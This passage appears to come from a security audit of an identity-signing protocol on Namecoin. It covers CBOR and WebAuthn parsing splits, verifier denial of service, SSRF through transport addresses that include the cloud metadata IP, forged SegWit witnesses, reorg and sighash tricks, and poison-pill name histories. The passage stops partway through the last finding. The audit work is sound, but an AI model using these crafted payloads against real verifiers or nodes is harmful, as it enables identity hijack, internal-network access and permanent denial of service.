### W-14 FIDO2 CBOR extension map and clientDataJSON are underspecified, so verifiers diverge
- **Anchors:**
  - `SPEC-01:81-84`: ordering, shortest form, duplicates, NaN and bignums are covered; UTF-8 validity, the form of simple values, validity of tags other than 2/3, the self-describe tag 55799, decimal-fraction keys and the empty map are not.
  - `SPEC-01:87`: C1 controls and noncharacters are banned, but decoded C0 controls are not, and "duplicate" is not defined after unescaping.
  - `schemas/common.schema.json` `DeviceSignatureEntry`: authenticator data 37 to 1024 bytes, clientData 2 to 2048 bytes.
- **Attack:** A malicious signer using a software authenticator varies the extension and clientData encoding to make verifiers split on one object.
  - ED=1 extension maps:
    - A text string holding invalid UTF-8: `a1 61 78 62 ff fe`.
    - `f8 10` / `f8 18`: two-byte simple values below 32, which RFC 8949 §3.3 treats as not well-formed.
    - Tag 2 wrapping a text string.
    - A root map wrapped in `d9 d9 f7`.
    - Keys `1` and tag 4 `[0,1]`, which are numerically equal.
    - The empty map `a0`.
  - clientDataJSON:
    - `{"type":"webauthn.get","type":"webauthn.create",…}`.
    - `"origin":"https://rp.example\n"`, which Python `re` with `$` accepts.
    - `"origin":"https://rp.example\u0000"`.
- **Property violated:** Deterministic `WIRE_SIGNATURE` within the module.
- **Why the spec permits it:** The rules list encoding constraints but not validity constraints, and no C0 ban applies to clientDataJSON strings.
- **Expected vs required verifier behaviour:** By intent, `WIRE_SIGNATURE`. Lax decoders admit.
- **Severity guess:** LOW. The attacker is the signer, the impact is a split, and only module-enabled verifiers are affected.
- **Phase-2 test idea:** `fido2-eddsa` soft-authenticator signatures over the variants above, run through the `owner_command` and `invocation` runners with the module enabled. Expect `WIRE_SIGNATURE` for every variant.

### W-15 Verifier CPU denial of service through constraint narrowing and Step 9b.3 key validation
- **Anchors:**
  - `SPEC-01:193`: bound O(|C|·|P|·|W|·|op|), with `|op| ≤ 256` and strings ≤ 512.
  - `SPEC-06:107`: candidate sets are computed for every parent capability j.
  - `SPEC-01:243`: validate every key, "even if unused".
  - `SPEC-01:201`, `:214`: 4 MiB tier-2 pages.
- **Attack:**
  - Narrowing: a self-issued root grant plus delegate, with 64 parent and 64 child capabilities on the same `(action,target)`. Each has 32 `where` keys, each an `in` of 256 strings of 512 bytes that differ only in the last byte. That is about 3×10^10 byte comparisons per invocation.
  - Key validation: a 4 MiB `seallink-tier2-name-history/1` page with about 60k compressed keys, every one decompressed at Step 9b.3 before any authentication.
- **Property violated:** Bounded verification cost.
- **Why the spec permits it:** The limits are individually small, but their product is large, and the key validation is mandated to run before authentication.
- **Expected vs required verifier behaviour:** Bounded and fast. Likely to take several seconds per request.
- **Severity guess:** LOW. Anchored grants cost fees; the tier-2 path is cheaper for the attacker.
- **Phase-2 test idea:** Time the reference verifier on these inputs.

### W-16 SL-IDEN-002 alias list misses forms that per-character ToUpper/ToLower comparison folds (U+0131 ı, U+0130 İ)
- **Anchors:** `SPEC-03:17`; `schemas/name-value.schema.json` `propertyNames.not.enum` (87 entries: Kelvin sign, long s, and the ﬅ/ﬆ ligatures only).
- **Attack:** The owner publishes `{"link":{"grant":"K1"},"lınk":{"grant":"K2"}}` (`6c c4 b1 6e 6b`). Strict readers ignore `lınk` as an unknown member. Readers that compare with `key.upper()=="LINK"` (Python), `equalsIgnoreCase` (Java), or `.toUpperCase()` (JavaScript, and .NET by the same per-character mapping) bind it to `link`. U+0131 uppercases to `I`, and U+0130 lowercases to `i`.
- **Property violated:** Unambiguous parsing of the name value across readers, which is the purpose of the alias ban.
- **Why the spec permits it:** The list was built from Unicode case folding, which excludes the Turkic mappings, rather than from per-character case mapping.
- **Expected vs required verifier behaviour:** By intent, `WIRE_DUPLICATE`. Actual: accepted.
- **Severity guess:** LOW. Affects only non-conforming case-insensitive readers.
- **Phase-2 test idea:** `name_resolve` with `lınk`, `LİNK` and `lİnk` variants; expect `WIRE_DUPLICATE`.

### W-17 Opaque-scheme transport endpoints accept bare private IP addresses, and network-specific NAT64 prefixes cannot be blocked
- **Anchors:**
  - `SPEC-01:235`, rule (4): "otherwise requires strict RFC 3986 opaque `<scheme>:<opaque>` syntax without `@`". Only `[ipv6]:port` and `<host>:<digits>` forms are host-checked.
  - `SPEC-01:241`: unknown schemes.
  - `SPEC-01:236`: "implementations MUST evaluate strictly this registry … rather than … `is_global` heuristics".
  - `registry/locator-schemes.json`: only the well-known NAT64 prefixes are listed.
- **Attack:**
  - Card `transports:[{"transport":"xmpp","address":"xmpp:127.0.0.1"},{"transport":"sip","address":"sip:10.0.0.1"},{"transport":"irc","address":"irc:169.254.169.254/x"}]` passes `WIRE_STRING`. A transport client that honours these addresses dials internal hosts.
  - An IPv6 literal inside an operator's network-specific NAT64 /96 passes as global unicast and reaches IPv4 metadata services. Because the registry is the "sole SSOT", the operator cannot add that prefix locally.
- **Property violated:** SSRF safety of transport endpoints.
- **Why the spec permits it:** The opaque fallback does no host validation, and local block-list additions are forbidden.
- **Expected vs required verifier behaviour:** By intent, `WIRE_STRING`. Actual: accepted.
- **Severity guess:** LOW.
- **Phase-2 test idea:** `wire_raw` card containing the transports above; record whether each is accepted.

### W-18 SL-IDEN-003 dormant `{"p":H}` enumeration has gaps, so cross-role key reuse goes undetected and verdicts depend on context
- **Anchors:** `SPEC-03:43`, items (i)–(iv): subsets of size 2 to |R|−1 only when |R| ≤ 8; only size-2 and size-(|R|−1) subsets when |R| ≥ 9; checks against "every key disclosed in the current verification context".
- **Attack:**
  - Set `link.grant = k_g` and `link.release = {"p":SHA256(JCS({"m":1,"pks":sort([k_g,k_fresh])}))}`. The pin mixes a known key with an unknown one, so no enumerated hash matches and the name value is accepted.
  - Release records signed by `k_g` alone (`m=1`) verify until the policy is disclosed in a context that also contains `k_g`.
  - After a `0x0b(grant)` compromise break rotates `link.grant`, the dormant release pin still accepts the compromised `k_g`.
  - Any 3-of-9 subset is likewise invisible.
- **Property violated:** Strict key-role separation; compromise containment.
- **Why the spec permits it:** The enumeration is a heuristic over known key sets only.
- **Expected vs required verifier behaviour:** By intent, `NAME_VALUE_INVALID`. Actual: accepted until disclosure.
- **Severity guess:** LOW. Requires a fault by the owner or wallet.
- **Phase-2 test idea:** `name_resolve` / `issuer_role` cases with such pins, before and after the release policy is disclosed.

### W-19 Inconsistent `fido2-es256` hashing wording; signCount and backup-state checks are only "MAY"
- **Anchors:**
  - `SPEC-01:62`: `p256` signs "pre-hashed `e` … without double-hashing".
  - `:65`: `fido2-es256` "Verifies over `SHA256(authenticator_data ‖ SHA256(client_data_json))`".
  - `:66`: `fido2-eddsa` signs "over `authenticator_data ‖ SHA256(client_data_json)`".
  - `:85`: "MAY additionally enforce policy `BS == 0` (and monotonic `signCount` …)".
- **Attack:**
  - An implementation that passes `SHA256(authData‖cdh)` as the message to an ECDSA-SHA256 API double-hashes. It rejects every genuine assertion, while a matching vendor signer produces signatures only that implementation accepts.
  - Cloned or synced passkeys are accepted by verifiers that do not track `signCount` and refused by those that do.
- **Property violated:** Interoperability and determinism; detection of cloned authenticators.
- **Why the spec permits it:** The word "over" means "message" for EdDSA but reads as "already hashed" for ES256, and counter tracking is optional.
- **Expected vs required verifier behaviour:** A single ES256 verification path. Implementations differ.
- **Severity guess:** LOW.
- **Phase-2 test idea:** A genuine browser ES256 assertion should be admitted; a double-hashed variant should return `WIRE_SIGNATURE`.

### W-20 Dangling or contradictory references; SL-ARCH-010 calls any such disagreement a release defect
- **Anchors:**
  - `SPEC-01:246` cites `schemas/migration.schema.json#/$defs/MigrationExportBundle`, which does not exist; the definition is in `schemas/invocation.schema.json`.
  - `SPEC-01:84`: "exact 2-byte `f9 7e 00`", which is 3 bytes.
  - `registry/crypto-algorithms.json` x25519: "rejecting all 12 RFC 7748 low-order u-coordinates", whereas `SPEC-01:68` lists the 5 canonical ones from cr.yp.to.
  - `SPEC-01:92` and `SPEC-03:186` say `allowed_origins`, but `schemas/runner-contract.schema.json:675` says `allowed_fido2_origins`.
  - `PROFILE-ssh-v1.md:113` says `operator`, but the schema says `operators`.
  - Card `transports[].transport` uses `^[a-z0-9._-]{1,64}$`, while `TransportKind` uses reverse-DNS names with `/`, so a statement transport cannot be mirrored in a card.
- **Attack:** Configuration under one name is silently ignored when implementations read the other. For example, a native allowlist never applied, or expected hosts falling back to `{expected_rp_id}`. Clean-room implementers resolve the references differently.
- **Property violated:** Single source of truth (SL-ARCH-010).
- **Why the spec permits it:** These are editorial drifts between prose and schema.
- **Expected vs required verifier behaviour:** One name and one schema location for each item.
- **Severity guess:** LOW. Most outcomes fail closed.
- **Phase-2 test idea:** A cross-reference lint over prose identifiers against schema `$defs` and runner-contract field names.

---

### Defended (no-exploit) observations
Each line is an attack tried against the text and the anchor that defeats it.

**Restricted JCS parsing**
- Duplicate keys, including escaped variants and surrogate sentinels, return `WIRE_DUPLICATE` (`SPEC-01:19`, `:205`).
- `null`, `-0`, floats, exponents, values above 2^53−1, and tokens longer than 16 digits return `WIRE_VALUE` / `WIRE_NUMBER` (`SPEC-01:20`, `:205`, `:210`).
- Non-canonical escapes (`A`, `\/`), a BOM, leading or trailing whitespace, and HTML-escaping serializers are rejected (`SPEC-01:18`, `:22`, `:24`, `:203`).
- C0, C1, DEL, noncharacters and unpaired surrogates in wire strings return `WIRE_STRING` (`SPEC-01:21`).
- Python regex `$` accepting a trailing newline is neutralized: every schema string carries `"not":{"pattern":"\n"}` and LF is banned outside four paths (`schemas/common.schema.json`).
- `uint53` versus `uint64_str` confusion is refused without coercion (`SPEC-01:36`). The `Uint64Str` regex was checked digit by digit and is exact up to 2^64−1 (`schemas/common.schema.json:73`).

**Domain separation and commitments**
- All signing digests use `H_tag(payload.type,…)`. The internal tags in `reserved_internal_domains` are disjoint from registered types (`registry/object-types.json`).
- Guardian approvals are bound to slot and name (`SPEC-01:131-134`).
- Merkle leaves, nodes and masks use distinct tags, with a fixed depth per set and the set kind, owner and network all bound (`SPEC-03:72-87`).
- The `seallink-clause/1` commitments are reused across clauses, claims and private bodies, but they are bound to their containers, and a claim's key must equal its map key (`SPEC-01:151`).

**Keys and signature policies**
- BIP-340 x-only keys have no negation or encoding aliases (even Y; `lift_x` rejects x ≥ p).
- `02X`/`03X` and `±A` negation pairs are blocked (`SPEC-01:125`).
- Explicit `"alg":"bip340"` and non-bip340 policies on role and guardian envelopes are rejected (`SPEC-01:126`; `SPEC-03:102`).
- Policy substitution fails: `signatures.policy` must exactly equal the authoritative policy, including `rp_id` (`SPEC-01:128`). The auth-challenge policy must also be self-consistent at the wire level (`SPEC-01:127`, `:246`).
- The SSHSIG 103-byte preimage layout is correct, and `sk-*` signatures cannot verify as `ssh-ed25519` (`SPEC-01:64`; `PROFILE-ssh-v1.md:23`).

**WebAuthn and the auth challenge**
- rpIdHash equals SHA256(rp_id). UP is required unconditionally, AT is forbidden, and ED=0 means exactly 37 bytes. `crossOrigin` and `topOrigin` are handled. The challenge must be base64url of the digest.
- `rp_id` must match `eff_rp` exactly, with no registrable-suffix matching, and IP-literal origins are forbidden.
- `expected_hosts` defaults to `{expected_rp_id}` on https:443. Scheme-less entries match https only, and `http://localhost` needs both the flag and an explicit entry (`SPEC-01:74-93`).
- Namespace-only `service_id` falls back only when `eff_exp_rp` is configured, and path-qualified bare hosts fail closed (`SPEC-03:186`).
- Purpose-scoped nonces stop replay between auth-upgrade and auth-challenge (`SPEC-03:178`).

**Module gating and Step 9b.4**
- Step 9a gates FIDO2 constructs while skipping user-keyed maps. Step 7b gates root and `payload.*` sub-kinds. FIDO2 policies are permitted on only six object types (`SPEC-01:126`, `:215`, `:224`).
- Step 9b.4 verifies signatures only on top-level envelopes. The schemas embed envelopes only in ticket, log-fraud and `MigrationExportBundle`, all listed (`SPEC-01:246`).
- log-fraud's `rec_b_raw_hex` stops a malformed embedded record from suppressing a fraud proof (`schemas/log.schema.json`).

**SSRF and locators**
- Every `LocatorUri`, `HttpsUri`, `RelayUri` and transport field in the schemas is covered by Step 9b.2.
- DNS rebinding is handled by resolving, then dialling the validated IP, with revalidation on every hop.
- Octal, hex, short and decimal IPv4 forms, trailing dots, uppercase hosts and zone IDs are refused. IPv4-mapped, 6to4, Teredo and well-known NAT64 addresses, userinfo, backslash, fragments and percent-decoded dot segments are blocked.
- CIDv1 requires canonical base32 padding and minimal varints. Magnet tracker and web-seed parameters are banned, and NIP-19 relay hints are SSRF-checked (`SPEC-01:235-241`; `registry/locator-schemes.json`).

**Profile-specific bindings**
- `agent/tool.resource_path` uses `NormalizedResourcePath` (no `.` or `..` segments, no backslash) and must equal the executed path, which blocks prefix traversal (`schemas/profile-agent.schema.json:6-14`; `PROFILE-agent-v1.md:50`).
- `mail/read` binds `folder`, `sender_domain` and `max_bytes` to server-observed metadata (`PROFILE-mail-v1.md:86`).

**Statement-head monotonicity**
- A device statement cannot roll back a role statement, because it needs `seq ≥ max(prev_device, prev_role)`. Conflicting ids at equal sequence numbers are refused. Foreign verifiers accept only role-class statements, which are strictly monotonic (`SPEC-03:102-103`).

**Constraint and quota structure**
- Duplicate quota tuples are refused, and uint32 row-range wrap is refused (`SPEC-01:249-250`).
- An empty `in`/`not_in` is impossible (`minItems:1`), `range` requires min ≤ max, and `hash_eq` is never a literal comparison (`SPEC-01:173`, `:183`).

**Name values**
- Case-fold aliases of `link`, `m` and `nostr`, including the Kelvin sign, long s and the ﬅ/ﬆ ligatures, are refused (`schemas/name-value.schema.json`).
- `nostr.*` keys must be on-curve and are SSRF-checked (`SPEC-03:23`).

---

## N — Namecoin Consensus, Scripts & Ownership Continuity (sub-reviewer N, verbatim)

### N-01 Tier-2 SPV owner-authorship forgery: `SegWitNameUpdateProof` never binds the witness to the owner policy (key, count, order, witnessScript)
- **Anchors:** `profiles/PROFILE-artifact-v1.md:73-84` (the "all 7 consensus-exact checks"; step 6 `:80-83`, step 7 `:84`), `:71` (Tier-2 defers to the unified authorship rule), `spec/SPEC-02-ledger-and-names.md:153` ("the spending witness satisfies `prev_owner_policy`"). Contrast Witness Profile W at `SPEC-02:207-208`, which states `HASH160(pk)==prog`, `SHA256(witness[-1])==prog`, `len(sigs)==m` and NULLDUMMY explicitly. Also `schemas/profile-artifact.schema.json#/$defs/SegWitNameUpdateProof` (description: "owner_authored requires SIGHASH_ALL and unchanged owner_policy"). Rules SL-ARTF-005, SL-LDGR-007.
- **Attack:** The attacker can produce one PoW-valid Namecoin block on a private branch: a merge-mining pool operator, or anyone on regtest. They hold zero keys, or one key of an m-of-n owner policy. Victim `id/v` is owned by `multisig 2-of-3 {A,B,C}` or `key{pk_v}`. The attacker builds `tx_X` (`nVersion=0x7100`). It spends the victim's latest name outpoint and creates a self-update to the same scriptPubKey with value `{"link":{"grant":"<att>","cred":"<att>"}}`. Witness variants:
  - (a) `["", ws]`: zero signatures;
  - (b) `["", sigA, sigA', ws]`: two ECDSA signatures by key A with different nonces;
  - (c) `["", sigB, sigA, ws]`: signatures out of key order;
  - (d) a substituted `witness[-1]`;
  - (e) P2WPKH `[sig_att, pk_att]`, where the attacker signs the BIP-143 digest built with the victim's scriptCode.

  The consensus-invalid `tx_X` is mined into an AuxPoW block that branches from the real tip and is presented in a `seallink-tier2-name-history/1` page.
- **Property violated:** Only the holder of `owner_policy` may author `link.*` (SL-LDGR-007, SL-IDEN-004). Also breaks Tier-1/Tier-2 parity.
- **Why the spec permits it:** Step 7 says only: "Every ECDSA signature in the name input witness MUST be canonical BIP-66 DER and verify over its exact BIP-143 sighash". It does not say against which public key, how many signatures, in what order, or that the witness key/script must hash to the program. Step 6 binds only `prev_output.trailing_script_pubkey == compile(cur_owner_policy)` and derives scriptCode from the policy. "Every signature" is vacuously true for zero signatures. SPV cannot fall back on consensus validation, so the 7-check list is the only gate. If satisfaction does fail, SPEC-02 §3.3 classifies the update as non-owner-authored, or as a custody break if it is a transfer, instead of rejecting it. That lets an attacker fabricate custody breaks.
- **Expected vs required verifier behaviour:**
  - *Required:* `TICKET_PROOF_INVALID` unless the name-input witness is an exact consensus-satisfying stack for `cur_owner_policy`: exact shape, NULLDUMMY, m signatures matched to keys in order, `witness[-1]`/pk bound to the program.
  - *Literal reading:* `owner_authored = writer_verified = tip_value_validated = true`, so the attacker's `link.*` is accepted.
- **Severity guess:** BLOCKER if any reference or clean-room verifier implements step 7 literally: one merge-mined block gives full identity hijack for every Tier-2 consumer. Otherwise HIGH, because the only SPV authenticity gate is normatively under-specified.
- **Phase-2 test idea:**
  1. On regtest, register names with 2-of-3 P2WSH and P2WPKH owners.
  2. Assemble blocks offline (trivial PoW) containing variants (a)–(e). Build pages from your own header chain; `submitblock` is not needed.
  3. Call `verify_tier2_name_history_page(expected_owner_policy=victim, require_writer=true)`. Expect `TICKET_PROOF_INVALID`; record any ADMIT or `writer_verified=true`.

### N-02 Tier-2 cross-page fork splice: the cursor is not bound to the page's terminal header, non-terminal pages need no freshness, and the checkpoint is caller-chosen
- **Anchors:**
  - `PROFILE-artifact-v1.md:68`: `last_block_hash` is checked only "whenever `trusted_checkpoint == null` OR `height >= headers[0].height`".
  - `:70`: tip-age freshness applies only to terminal pages (`has_more == false`).
  - `:57`: `minimum_chainwork` is enforced only "whenever `minimum_chainwork > 0`".
  - `:58-60`: `next_header_checkpoint` is optional on the wire; "Callers advance their local `trusted_checkpoint`" is stated only for pre-registration bridges.
  - `:63`: the checkpoint may come from a local syncer, a release pin, or k≥2 providers.
  - `:102`, and OPEN-QUESTIONS.md `:13` (OQ-002 open).
  - `schemas/profile-artifact.schema.json#/$defs/NameHistoryCursor` has no tip-header or chainwork field.
- **Attack:**
  - **Page 1** (`has_more=true`): real history up to update `u_k`, then a private branch of at least one PoW block. It can be mined at leisure because there is no freshness check. The branch either omits later real updates (`0x0b`, a `link.release` rotation) or carries an N-01 forgery. The verifier returns `next_cursor` = S_fork at height c.
  - **Page 2** (`has_more=false`, `updates=[]`): honest headers starting at a checkpoint the client legitimately took from its own header syncer (height X > c), with a fresh tip.
  - Because c < `headers[0].height` and the checkpoint is non-null, `last_block_hash` is never checked against page 2. An empty terminal page only needs: no expiry at X (`X < c + D`), `prev_h >= prev_h_u`, an owner-policy match, and the writer flags. Result: a fresh ADMIT of the forked state.
  - **Variant:** pre-registration bridge pages served from a fork make the caller "advance its local `trusted_checkpoint`" onto the fork. That poisons the checkpoint and eclipses later honest pages.
- **Property violated:** All pages of a multi-page proof must lie on one PoW chain (prefix authenticity).
- **Why the spec permits it:** The `last_block_hash` condition quoted above. No MUST requires a post-registration continuation page to start at the previous page's computed `next_header_checkpoint`. `NameHistoryCursor` carries no tip hash or cumulative work.
- **Expected vs required verifier behaviour:**
  - *Should happen:* the cursor binds the verified tip header (hash, height, work), and each continuation page must start at it or prove ancestry; otherwise `TICKET_PROOF_INVALID`.
  - *Spec text allows:* ADMIT.
- **Severity guess:** HIGH. It turns any one-block private-fork artefact (N-01, N-14, omission) into a fresh accepted result with no race against the honest chain.
- **Phase-2 test idea:**
  - Build a regtest fork F with one stale-timestamp block. Serve page 1 over F (`has_more=true`), then serve page 2 as an empty terminal page from the honest chain with checkpoint at honest X > c. Expect `TICKET_PROOF_INVALID`.
  - Repeat with bridge pages over F followed by an honest registration page.

### N-03 A reorg that shifts the `0x0b` inclusion height makes the compromise break a permanent `CHAIN_FRAME_INVALID` brick and revives forged pre-frame items
- **Anchors:**
  - `SPEC-02:156` and `SPEC-02:271`: "upper bound `h_c <= confirmed_height` ... ALWAYS checked FIRST (`CHAIN_FRAME_INVALID`)".
  - `SPEC-02:269`: malformed frames on owner-authored updates "act strictly forward-only ... never invalidating earlier historical facts at `at_height < h_frame`".
  - `SPEC-05:111`: "`reg_h <= h_c <= inclusion_height`".
  - `SPEC-05:107-109`: eternal and `log_tracked` items are verified at `h_anchor`.
  - `PROFILE:71`: same rule in Tier-2.
  - `registry/refusal-codes.json` `CHAIN_FRAME_INVALID` (`retryable:false`).
- **Attack:**
  1. The attacker steals a `cred` or `release` key and anchors forged eternal items at heights ≥ t0.
  2. The owner notices at tip T and broadcasts a self-update `0x0b(role=cred, compromised_policy=P, h_c=T)`. A "from next block" break would use `h_c=T+1`.
  3. A pool with a short-reorg capability rebuilds from T−2 (from T−1 if `h_c=T+1`) and includes the owner's transaction at height T−1 < `h_c`.
  4. The frame now fails `h_c <= confirmed_height`, so it is malformed. Live resolution of the issuer is permanently `CHAIN_FRAME_INVALID`, the break never applies, and forged items anchored in [`h_c`, `h_frame`) are "never invalidated" at their `h_anchor`.

  A non-adversarial variant: a queued or pre-signed `0x0b` with `h_c ≥ tip+2` is mined early.
- **Property violated:** An owner's compromise break should be robust to its inclusion height. A reorg should not convert a revocation into identity death plus forgery acceptance.
- **Why the spec permits it:** The validity predicate depends on height, and the spec mandates "malformed ⇒ permanent forward-only". There is no clamp or inert-retryable mode, and no wallet rule such as `h_c ≤ tip − reorg margin`.
- **Expected vs required verifier behaviour:**
  - *Should happen:* clamp `h_c` to `confirmed_height`, or treat the frame as inert and retryable rather than bricking; wallets MUST choose `h_c ≤ tip−6`.
  - *Spec requires:* a permanent `CHAIN_FRAME_INVALID` brick plus survival of the forged items.
  - *Divergence:* a stateful verifier that wrote `CRED_ISSUER_CLOSED` before the reorg now disagrees with fresh verifiers.
- **Severity guess:** HIGH. Permanent issuer loss and resurrected forgeries for the price of a 1–2 block reorg, which is plausible given Namecoin pool concentration.
- **Phase-2 test idea:** Two-node regtest reorg as above. Run live `resolve_name`, and `verify_credential` for an item anchored in [`h_c`, `h_frame`), before and after the reorg, on both stateful and fresh verifiers.

### N-04 "Poison-pill" name history survives authorized transfers (time bombs from a seller, registrar, or PSBT coordinator)
- **Anchors:**
  - Custody preserved across a `SIGHASH_ALL` transfer: `SPEC-02:156`.
  - Forward-only kill frames: `SPEC-02:272` (`0x15`–`0x1f` → `ORIGIN_STATUS_INCOMPLETE`), `SPEC-02:269` (malformed frame), `SPEC-02:271` (owner-authored `0x13` → live `ORIGIN_STATUS_INCOMPLETE`).
  - Permanent update cap: `SPEC-02:38` and `:334` (>16,384 "permanent").
  - Superseded-value rule: `SPEC-03:44` ("superseded historical owner-authored values enforce <= 520 B + valid UTF-8/Restricted JCS + duplicate-key / case-fold reserved-alias rejection ... across ALL updates"), `SPEC-02:138`.
  - Unscoped log freeze: `SPEC-05:114` (an unscoped `log_seal` break "freeze[s] ALL `0x14` logs under (issuer.name, issuer.registration)").
  - `SPEC-04:35`: the spec already knows the "pre-acquisition seller" threat, but `valid_from_height` exists only for origin-issuer pins.
- **Attack:** Prior holder H — a seller, a registrar that did `FIRSTUPDATE` to its own script, or a compromised PSBT coordinator during a routine renewal — makes one owner-authored `SIGHASH_ALL` self-update carrying one of:
  - (a) a 42-byte SLNK `0x15` frame;
  - (b) a malformed SLNK such as `6a4c05534c4e4b0b`;
  - (c) a value like `{"m": {"h":"…","s":1}}` (whitespace) or `{"Link":1}`;
  - (d) `0x0b(role=log_seal, h_c=reg_h)` with no `log_id`;
  - (e) 16,385 updates pre-loaded;
  - (f) a valid `0x13` using an H-controlled consenting B_2.

  H then transfers to buyer B with `SIGHASH_ALL`. B's clean self-updates never recover: live resolution is refused forever (a, b, c, e, f), or every future B log checkpoint is `CRED_ISSUER_CLOSED` (d).
- **Property violated:** The "zero permanent poisoning" intent (`SPEC-02:154`), and recoverability for custody successors.
- **Why the spec permits it:** None of these constructs is custody-segment-scoped, and custody only breaks on non-`SIGHASH_ALL` or unsupported hops. Each construct is explicitly forward-only or permanent.
- **Expected vs required verifier behaviour:**
  - *Expected:* an authorized transfer or new segment resets value and frame taint, and an unscoped `log_seal` freeze binds only logs rooted at or before the frame.
  - *Required:* permanent refusal.
- **Severity guess:** MEDIUM-HIGH. Permanent DoS of purchased or registrar-provisioned names, and of any identity whose renewal pipeline is subverted once.
- **Phase-2 test idea:** For each of (a)–(f) on regtest: plant the pill, transfer, clean self-update, then run live `resolve_name` and `verify_log_checkpoint` on a log rooted post-transfer. Check Tier-2 parity.

### N-05 One cosigner's sighash flag (0x81, 0x41, 0x00) turns the emergency rotation into a custody break and voids the `0x0b`
- **Anchors:**
  - `SPEC-02:153`: the `SIGHASH_ALL` qualification.
  - `SPEC-02:155` and `SPEC-05:111`: the mandated two-transaction emergency (`tx1` rotate, `tx2` self-update with `0x0b`).
  - `SPEC-02:156`: a break is "a transfer ... whose `prev_input` failed `SIGHASH_ALL`"; a post-break `0x0b` with `h_c < current_h_seg` is "strictly inert".
  - `SPEC-05:128`, `:170`: `require_custody_chain` defaults to true.
  - `PROFILE:84`.
  - `chainview.schema.json#/$defs/ChainViewPrevInput/properties/sighash_bytes`.
- **Attack:** The owner policy is m-of-n, and the attacker controls one required signer (HSM, MPC share, insider) or the PSBT coordinator (`PSBT_IN_SIGHASH_TYPE=0x81`). `0x81` is standard and still commits to all outputs, so honest reviewers see identical outputs.
  1. `tx1` (P1→P2) carries one `0x81` signature, so it is a custody break with `h_seg = h_tx1`.
  2. `tx2` (P2→P2) with `0x0b(h_c < h_tx1)` is therefore inert.
  3. Forged items in [`h_c`, `h_tx1`) stay valid, and `custody_broken` latches forever, so the registration can never again issue default-verifiable credentials.

  Variant: a `0x81` on any self-update carrying `0x0b`, `0x10` or `0x13` silently neutralises that frame.
- **Property violated:** The owner's compromise response must be effective. Transactions identical in txid and outputs should not flip meaning on one cosigner's flag.
- **Why the spec permits it:** Authorship is keyed on per-signature sighash bytes. There is no wallet or PSBT MUST forbidding non-`0x01`, and no warning.
- **Expected vs required verifier behaviour:**
  - *Owner expects:* the break is effective.
  - *Spec requires:* inert frame plus permanent `custody_broken`.
- **Severity guess:** MEDIUM-HIGH. A single insider silently nullifies incident response.
- **Phase-2 test idea:** Regtest 2-of-2: `tx1` with signatures [0x81, 0x01], then `tx2` with `0x0b`. Run `verify_credential` for anchors in the window, and inspect `h_seg` and `custody_broken`. Check Tier-2 parity.

### N-06 Undefined SLNK-output recognition for near-miss OP_RETURNs splits implementations (brick vs ignore; `0x0b` valid vs void)
- **Anchors:** `SPEC-02:217` and `:220`, `:267` (SLSC), `:269-274`. Rule 1 names only "non-minimal `OP_PUSHDATA1`/`OP_PUSHDATA2`/`OP_PUSHDATA4` pushes of the 5-byte `SLNK<action>` prefix". `:273` (advisory range must be v1 42/74B). `registry/opreturn-actions.json` `header_format`. `SPEC-00:113` (any disagreement makes the release defective).
- **Attack:** An owner-authored renewal (standard: single OP_RETURN, ≤83 B) carries one of these near-misses:
  - `6a06534c4e4b0b00`
  - `6a04534c4e4b0b…`
  - `6a4c06534c4e4b0b00`
  - `6a0100 05534c4e4b0b2a…`
  - `6a05534c4e4b0b` (7 bytes)

  Alternatively, a canonical `0x0b` plus one near-miss second OP_RETURN is mined directly. Implementation A (substring or "carries SLNK") returns `CHAIN_FRAME_INVALID` as malformed or duplicate: a permanent brick, and the `0x0b` is void. Implementation B (first push equals the 5-byte prefix) ignores it. A malicious issuer or coordinator can thereby choose verifier-specific outcomes. With A, forged pre-frame eternal items are admitted. A future `0x20` frame of a non-42/74B size bricks v1.0 verifiers even though it is called "ignorable".
- **Property violated:** Deterministic consensus on name history across conforming verifiers.
- **Why the spec permits it:** Membership in "SLNK OP_RETURN" is never defined beyond the canonical layout.
- **Expected vs required verifier behaviour:** A normative recognizer, for example "first data push of any push opcode whose bytes start with `534c4e4b`", with vectors.
- **Severity guess:** MEDIUM.
- **Phase-2 test idea:** Differential run (reference, Go and Rust runners) over these scripts in owner-authored updates.

### N-07 Outer-envelope-first vs authorship-first ordering lets non-owners brick names on literal implementations
- **Anchors:**
  - `SPEC-02:269`: "EVERY confirmed entry carrying an SLNK OP_RETURN output MUST be validated in strict outer-before-semantic precedence".
  - `SPEC-02:270`: "Outer envelope check (always FIRST -> `CHAIN_FRAME_INVALID`)".
  - Contrast `SPEC-02:154`: "malformed ... frames ... on ANY non-owner-authored update ... completely inert ... MUST NEVER permanently brick".
  - `SPEC-02:137`: authorship before decoding is stated for values only.
  - `PROFILE:71`: in Tier-2, frames are evaluated only when `owner_authored`.
- **Attack:** A third party inserts a malformed or duplicate SLNK into an entry it legitimately authors:
  - (a) a registrar-funded `FIRSTUPDATE` to the user's script;
  - (b) a seller's transfer;
  - (c) completing an owner's `SIGHASH_SINGLE|ACP` or `NONE` signature with an extra `6a4c05534c4e4b0b` output.

  A verifier that follows `:270` literally refuses `CHAIN_FRAME_INVALID` forward-only; one that follows `:154` ignores it.
- **Property violated:** Non-owner entries are inert.
- **Why the spec permits it:** The precedence statements contradict each other for Tier-1.
- **Expected vs required verifier behaviour:** ADMIT/inert vs a permanent brick, depending on reading.
- **Severity guess:** MEDIUM. A third-party permanent DoS plus a Tier-1/Tier-2 split.
- **Phase-2 test idea:** Vectors (a)–(c) asserting ADMIT, run across implementations.

### N-08 Successor or cold-key thief can revoke retroactively; custody-break isolation never fires for realistic theft
- **Anchors:**
  - `SPEC-02:156`: a break happens only on non-`SIGHASH_ALL` or unsupported hops.
  - `SPEC-05:107`: "an eternal diploma survives both issuer and subject name expiry/transfer" — contrast `SPEC-05:112`: "MUST NEVER sell or transfer ... since the buyer inherits `0x0b` break authority".
  - `SPEC-05:111`: `h_c ≥ reg_h` is the only lower bound.
  - `SPEC-05:114`: `log_seal` freezes can be unscoped.
  - `PROFILE:31` (Gatekeeper `ActorRegistrationPin` "surviving planned cold `owner_policy` rotation") and `SPEC-04:35` (rotation-invariant `TrustedOriginIssuerPin`).
- **Attack:** The attacker obtains the issuer's cold `name_owner` key (or simply buys the name).
  1. Transfer P1→P_T with `SIGHASH_ALL`. This is not a break.
  2. Self-update with `0x0b(role=cred|notary|release, compromised_policy=<each historical policy>, h_c=reg_h)` and `0x0b(log_seal, h_c=reg_h)`. Every historical eternal or `log_tracked` item, and every log, dies.
